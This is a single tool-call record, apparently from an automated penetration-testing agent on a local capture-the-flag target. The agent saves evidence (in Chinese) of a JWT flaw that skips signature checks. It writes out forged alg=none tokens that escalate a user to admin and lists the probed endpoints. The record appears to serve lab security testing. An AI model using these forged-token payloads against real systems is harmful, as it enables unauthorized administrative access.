# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"JWT 未校验签名导致垂直提权（已确认）：\n1) 登录签发的 token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciJ9. （alg=none，签名段为空）。\n2) 将 payload 改为 {\"username\":\"user\",\"role\":\"admin\"}（Base64URL: eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ），仍保持 alg=none 且签名段为空：GET /profile -\u003e 200 OK，body=\u003ch1\u003eADMIN\u003c/h1\u003e\u003ca style=\"display:none\" href=\"/gettheflag\"\u003eGet the Flag\u003c/a\u003e。role=user 原始 token 同路径返回 200 body=\u003ch1\u003eUSER\u003c/h1\u003e。\n3) 进一步验证签名完全不参与校验：alg 改为 HS256 且签名仍为空（token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.）-\u003e GET /gettheflag 200；签名段填任意字符串 \"unsigned\" -\u003e GET /gettheflag 200。证明服务端完全不校验签名，仅 Base64 解码 payload 并信任 role。\n4) 鉴权逻辑对照：role=user token GET /gettheflag -\u003e 403 {\"message\":\"Unauthorized\"}；无 token -\u003e 302 /login；伪造签名 token 被截断/无法解析 -\u003e 401 {\"message\":\"Invalid token\"}。\n5) 隐藏入口 /gettheflag 对 admin token 返回 200 但 Content-Length: 0（空 body）；POST 该路径 405 Allow: GET, HEAD, OPTIONS；/gettheflag/、/api/gettheflag、/flag、/flag/、/getflag、/admin/flag、/home、/panel、/gettheflag.json、/gettheflag/flag 均 404。flag 明文尚未出现在 HTTP 响应体中。","identifier":"jwt_unsigned_privilege_escalation","state_delta":"{\"nodes\": [{\"id\": \"vuln:jwt-unsigned-role-escalation\", \"type\": \"vulnerability\", \"attributes\": {\"type\": \"JWT signature not verified\", \"endpoint\": \"http://127.0.0.1:5003/profile, http://127.0.0.1:5003/gettheflag\", \"payload\": \"eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.\", \"impact\": \"vertical privilege escalation user-\u003eadmin\", \"status\": \"confirmed\"}}, {\"id\": \"http://127.0.0.1:5003/gettheflag\", \"type\": \"service\", \"attributes\": {\"auth\": \"admin role required\", \"responses\": \"200 empty for admin, 403 for user, 401 invalid token\", \"methods\": \"GET,HEAD,OPTIONS\"}}], \"edges\": [{\"from\": \"http://127.0.0.1:5003\", \"type\": \"has_vulnerability\", \"to\": \"vuln:jwt-unsigned-role-escalation\"}, {\"from\": \"vuln:jwt-unsigned-role-escalation\", \"type\": \"enables\", \"to\": \"http://127.0.0.1:5003/gettheflag\"}]}","tool_name":"do_http_request"}
```

